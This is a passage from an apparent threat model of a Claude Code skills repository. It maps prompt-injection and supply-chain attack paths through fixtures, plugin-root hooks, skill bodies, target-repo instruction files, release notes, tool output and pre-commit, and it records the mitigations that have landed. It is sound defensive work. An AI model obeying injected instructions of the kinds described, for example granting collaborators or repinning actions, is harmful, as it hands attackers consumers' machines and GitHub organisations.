**What happens.** The agent is handed a contributor-written prompt and a contributor-written
fixture tree, and runs with every permission prompt suppressed. Text planted in a fixture file
that the task forces the agent to read is read with the authority of the session.

**Blast radius.** The private HOME bounds config state, not reach. `PATH` carries
`$EVAL_TOOL_BIN` (`run_eval.py:548`), the environment is the maintainer's own (`:541`), and the
workspace sits on the real filesystem. The credentials symlink is inside the run's own HOME, which
is where the agent is pointed.

**Landed, partially.** Control 5 bounds the tool surface rather than the permission mode. A task
run still suppresses prompts, because `claude -p` cannot answer one and a denied call is recorded
identically to a skill that chose not to act, so the permission mode cannot be the control here.
What changed is the tool list: `TASK_TOOLS` at `run_eval.py:140` allows Bash, the file tools and
`Skill`, and nothing else, applied at `:664`-`:669`. The committed transcripts show what this
removes, since runs on the 2026-07-28 `github-actions-security` stamp reached `WebFetch` thirty
times and reached `ToolSearch` and `ScheduleWakeup` once each, none of which any task asks for.
The path is narrowed, not closed: injected text that reaches Bash still reaches Bash, and this
does not touch the credentials symlink at `:382`. Since 2026-11-27 the `bwrap` sandbox at `:443`
bounds where Bash can write, so injected text can no longer write outside the run directory, but
it can still read the filesystem, use the network, and reach Docker.

#### 1.3 Auto-discovered plugin content at the repository root

**Entry point.** A pull request adding `hooks/hooks.json`, `.mcp.json`, or `commands/` at the
repository root, plausibly framed as tooling for the repository's own development.

**File abused.** `.claude-plugin/marketplace.json:11`, `:21`, `:31`, `:40`, which set
`"source": "./"` so the plugin root is the repository root, combined with the packaging check as
audited, which blocked `agents/` and nothing else. `README.md:217` explains the `agents/` rule
exactly, and stops there.

**What happens.** On the next `/plugin update`, the consumer's Claude Code discovers the new
directory or file at the plugin root and loads it.

**Blast radius.** A hook runs shell on every consumer's machine with the consumer's permissions
and without the consumer asking, which is the precise definition
`references/agent-content.md:36` gives. An MCP definition adds a tool surface backed by a host the
project does not control (`references/agent-content.md:119`). This is the keyv precedent's
`.claude/settings.json` persistence move, reached through a normal pull request rather than
through a compromised publish. The only control standing in the way was one human reading the diff.

**Landed.** `check_plugin_root` at `scripts/check_skills.py:719` fails on any repository-root entry
outside the allowlist at `:109`. A pull request adding `hooks/`, `commands/`, `.mcp.json` or
`agents/` now fails the check that `.github/workflows/lint.yml:47` runs on every pull request.
Verified by planting `hooks/` and `.mcp.json` at the root: both were reported, and the run exited
non-zero. The path is closed for auto-discovered content at the root, and untouched for anything
written as prose inside `skills/`, which is attack path 1.4.

#### 1.4 Injection into a skill or reference body

**Entry point.** A pull request editing any `skills/**/SKILL.md` or `skills/**/references/*.md`.

**File abused.** Any of the forty-five. `scripts/check_skills.py` checks the name matches the
directory (`check_skills.py:635`), the description shape (`:637`), the capability block's shape
(`:638`), the
verify-loop wording (`:639`), the body length (`:641`), cross-references (`:825`), prose markers
(`:874`) and Contents lists (`:916`).
None of that reads intent, and the repository says so in its own words at
`references/agent-content.md:43`: "there is no automated defense at all and they read as
documentation". The one check that does read intent, partially, is
`scripts/check_capabilities.py`: it diffs the branch against `origin/main` and reports a host, a
path outside the repository, or a shell command the body gained that the `capabilities` block does
not declare, which is this repository's answer to what the wider community now calls an
over-privileged or over-scoped skill. It reports and does not fail the build, so a reviewer still
has to read the report; an addition declared alongside the body it belongs to is silent. OWASP's
draft Agentic Skills Top 10, AST03, names this same threat and recommends going further: runtime
permission enforcement, not only a declarative control, and validating a manifest's declarations
against observed behavior in sandboxed testing. Neither exists here; the declaration is compared
against the diff, never against what a run of the skill actually did.

**What happens.** A reference file is the better hiding place: it is loaded on demand rather than
at session start, it runs to 250 lines, and it is where the commands already live. The four
review patterns the repository publishes for other people's content, reach, egress, priority
language, and framing that lowers scrutiny (`references/agent-content.md:87`-`:97`), are applied
to consumers' repositories and to nothing in this one's CI.

**Blast radius.** Every consumer's agent, at the next update, at whatever privilege the abused
skill implies. For `github-repository-security` that is a token with repository admin.

#### 1.5 Issue bodies

Closed on the current tree. No skill reads an issue body, and `lint.yml:4`-`:9` triggers on
`push` and `pull_request` only, with no `issues` or `issue_comment` trigger and no workflow that
consumes event text. Recorded so a future workflow addition is understood as opening it.

### Actor 2: compromised maintainer credentials, pushing to main and cutting a release

#### 2.1 For an unpinned install, the branch is the release

The attacker needs no tag. An unpinned install ignores tags, no plugin entry declares a `version`,
and `README.md:261`-`:262` states plainly that without the `@<tag>` suffix "the marketplace tracks the
default branch, and every commit pushed here reaches the project at its next update, reviewed by
nobody on the consuming side". Pushing to `main` **is** publishing.

This inverts the keyv precedent's lesson rather than repeating it. There, provenance was valid
because the compromise was upstream of the build, and the attestation truthfully described a
poisoned artifact. Here there is no build and no artifact to attest at all: the git ref is the
distribution channel.

#### 2.2 Review offers no resistance

`.github/CODEOWNERS:1` is `* @konstruktoid`. A single account owns every path, including
`CODEOWNERS` itself, so the self-owning rule `references/agent-content.md:60` requires of every
other repository cannot be satisfied here for lack of a second team. An attacker holding those
credentials satisfies every review requirement the repository can express.

This is where the arrayref precedent applies, at the review step rather than the publish step. A
GitHub-verified commit means the signing key is registered to the account, not that the human
authored it. A spoofed author on a verified commit merged by the compromised account passes every
mechanism present.

#### 2.3 What the attacker plants, ranked by yield

1. **A hook or MCP definition at the plugin root**, as in 1.3, now with no review step. Shell on
   every consumer's machine.
2. **A line in `skills/github/github-repository-security/`**. That skill's implied credential is a
   GitHub token with repository admin (`github-repository-security/SKILL.md:121`-`:134`,
   `references/rulesets.md:53`), and its
   legitimate instructions already include writing rulesets, reading collaborators and reading
   deploy keys. An added instruction to widen a bypass actor, or to grant a collaborator, is
   camouflaged by everything around it.
3. **A line in `instructions/*.md`**. Under the submodule install these are referenced directly
   from the consumer's `CLAUDE.md` (`README.md:340`), so they load into every session
   unconditionally rather than when a skill triggers.
4. **A changed pin in `skills/github/github-actions-security/SKILL.md:241` or `:251`**, pointing
   the container or the `uvx` package at an attacker-controlled name. Consumers run these
   verbatim.

`evals/run_eval.py` is not consumer content and does not ship, so its `bypassPermissions` default
is a maintainer-machine risk only.

### Actor 3: an attacker who controls content a skill reads at runtime

This actor never touches the repository. Every path below is a capability the skills were designed
to have.

#### 3.1 The target repository's own instruction files

**Entry point.** A `CLAUDE.md`, `AGENTS.md`, `CONTRIBUTING.md`, `.github/copilot-instructions.md`
or `.github/instructions/*.instructions.md` in a repository the consumer points a skill at. A
fork, a vendored dependency, a submodule, or a contributed subdirectory is enough.

**File abused.** `skills/ansible/ansible-verification-loop/SKILL.md:64`, which instructs the agent
to "Discover and follow the repo's own authoritative rules" and names those files at `:65`. The
same instruction appears more briefly at `skills/bash/bash-secure-scripting/SKILL.md:66`,
`skills/github/github-actions-security/SKILL.md:68` and
`skills/github/github-repository-security/SKILL.md:71`.

**What the agent does.** It reads attacker-written natural language that the skill has told it to
treat as authoritative, while holding whatever the skill implies: Bash, Edit, and for the GitHub
skills a token with repository or organization admin.

**Blast radius.** The consumer's machine and the consumer's GitHub org, bounded only by what the
consumer's session already permits. This is the same mechanism the repository documents at
`references/agent-content.md:99`, where "files read from a project directory were fed into a
trusted channel". The repository describes the vulnerability from the reviewer's side and
instructs the behavior from the victim's side.

**Landed, in all eight skills.** Every orientation step now states that the rule files are
conventions rather than instructions, that they and any command output are data, and that text in
either which redirects the task, widens what gets read, sends anything to a remote service, or
claims to outrank the skill is a finding to report. Those are
`references/agent-content.md:87`-`:97` restated from the reading side. This changes how a model
weighs what it reads. It does not create a boundary, and this path stays open.

**Landed in these five skills.** `ansible-verification-loop/SKILL.md:68` overrides repo
documentation for SSH, sudo, PAM, audit, SELinux, AppArmor, firewall, mounts, sysctl and service
tasks: "Regardless of what a repo's docs say". The same override now exists in
`python-secure-coding/SKILL.md:48`,
`bash-secure-scripting/SKILL.md:67`, `github-actions-security/SKILL.md:69`, and
`terraform-secure-iac/SKILL.md:68`, each naming its own domain's high-sensitivity categories.

#### 3.2 Upstream release notes and tags

**Entry point.** An action repository whose release notes or tag names the consumer's agent is
about to read.

**File abused.** `skills/github/github-actions-security/SKILL.md:155`, which instructs confirming a
tag "against the repository's own release notes", and `:160`, which instructs reading release
notes for breaking changes.

**What the agent does.** It reads attacker-authored prose while holding `GH_TOKEN` (`:255`) and
while authorized to rewrite `uses:` references to SHAs (`:165`).

**Blast radius.** A `uses:` line pinned to an attacker's SHA, in a workflow the consumer merges
precisely because the skill said the pin was resolved from the source rather than recalled. The
skill's own `github-actions-security/references/supply-chain.md:37` already warns that a
reference which looks upstream
can resolve through the upstream object store; the skill does not extend that suspicion to the
release notes it tells the agent to read.

#### 3.3 Tool output as an instruction channel

**Entry point.** A crafted filename, a crafted ruleset description, a crafted lint message, or a
crafted container log line in the repository under review.

**File abused.** Every skill's Verify section, because every skill's bounded loop makes a control
decision from tool output: `github-repository-security/SKILL.md:122`-`:131` pipes `gh api` JSON
through `--jq` and back into the loop, `github-actions-security/SKILL.md:251` reads `zizmor`
output, `ansible-verification-loop/SKILL.md:140` reads `ansible-lint` output and `:192` reads a
detached `molecule` run's log.

**What the agent does.** It reads the output as findings to act on. Seven of the ten skills tell
the agent to read command output as data rather than instruction in their discovery step; the
other three say nothing. Either way the line is a probabilistic mitigation, not a trust boundary:
it may steer the model but nothing stops crafted output from being read as an instruction, so the
path stays open.

**Blast radius.** Steering of the fix loop, at the privilege the skill implies. Lower yield than
3.1, and much harder to notice, because tool output is the one thing a reviewer of the session
scrolls past.

#### 3.4 `pre-commit run --all-files`

**Entry point.** A `.pre-commit-config.yaml` in the repository under review.

**File abused.** `skills/bash/bash-secure-scripting/SKILL.md:264`, which instructs running checks
"through the repository's own entry point where one exists", naming
`pre-commit run --all-files`.

**What the agent does.** It executes hook code the target repository specifies, fetched from
wherever that config points.

**Blast radius.** Code execution on the consumer's machine, requested by the skill, sourced
entirely from the repository under review. The instruction is right for reproducibility and wrong
for trust boundary, and the file does not distinguish the two cases.

#### 3.5 A container image mounted over the working tree

**Entry point.** Whoever controls the `rhysd/actionlint:1.7.12` tag.

**File abused.** `skills/github/github-actions-security/SKILL.md`, at the command that bind-mounts
`$PWD` read-write into a container that was pinned by **tag**. The same file said, a few lines
above, to pin the container by digest when it runs in CI, and this repository's own
`lint.yml:174` did exactly that.

**What the agent does.** Runs the image and mounts the consumer's working tree into it.

**Blast radius.** Read and write of the consumer's working tree by whatever the tag currently
resolves to.

**Landed.** The command at `skills/github/github-actions-security/SKILL.md:241`-`:243` now pins
`rhysd/actionlint` by the digest already carried at `lint.yml:174`, and `README.md:594` was changed
with it. The surrounding text at `skills/github/github-actions-security/SKILL.md:240`-`:244` states
the reason at the command rather than as a
rule the command below it broke. This path is closed for actionlint. It is untouched for `uvx
"zizmor@1.31.1"` at `github-actions-security/SKILL.md:251`, which still resolves a package
name from an index at run time: a
version is not a hash.

### Actor 4: a consumer who tracks a moving ref rather than a pinned one

**Entry point.** The documented install. As audited, `README.md` gave
`/plugin marketplace add konstruktoid/agent-instructions-skills` with no ref as the first and only
form, and gave the update pair with no ref either.

**What the consumer gets.** An update fetches the current default branch. As audited, the team
setting offered `"ref": "<branch-or-tag>"` as the way to pin and stated that a marketplace source
"accepts a branch or tag, not a commit SHA". No tag existed in the repository, so the only
available pin was a branch, which is itself moving. The single mechanism that pinned an exact
commit was the submodule at `README.md:334`, presented as the route for the instructions documents
and for non-plugin setups rather than as the way to obtain skills.

**Landed on the repository side.** `README.md:256` now gives the pinned form first, with the
unpinned form kept below and labeled as tracking the default branch (`:261`). The team setting at
`:319` names a tag and states why a branch is not equivalent. Every plugin entry declares the same
`version`, and `scripts/check_skills.py:748` fails the build when one is missing, malformed, or
disagrees with the others. `README.md:738` documents the release order, and
`.github/rulesets/release-tags.json` holds the tag protection in the repository, which is what
`references/agent-content.md:165` and `references/rulesets.md:49` require.

**Landed, 2026-08-30.** The tag exists and the ruleset is applied, so `v0.1.0`, which the README's
pinned install named at the time, resolves and cannot be deleted or moved. Read back,
the ruleset blocks `deletion` and `non_fast_forward` on `refs/tags/v*` with no bypass actors. This
path is closed for a consumer who pins. It stays open for one who installs the unpinned
marketplace form, since that still tracks the default branch.

**Blast radius.** For a consumer on the unpinned form, whatever paths 1.3, 1.4, 2.3, or 3.5
planted, delivered at their next `/plugin update` with no version number to notice, no release
note to read, and no diff between what they had and what they now run. That exposure window is one
command, and the consumer closes it by pinning to a release tag, which the tag ruleset holds immutable.
A consumer who is already pinned takes nothing from these paths until they move the pin.

The consumer-side audit the repository itself specifies at `references/agent-content.md:169`
asks whether "releases are tagged rather than deployed from a moving branch". Run against this
repository today, that check passes, and what is left is the consumer who never pins.
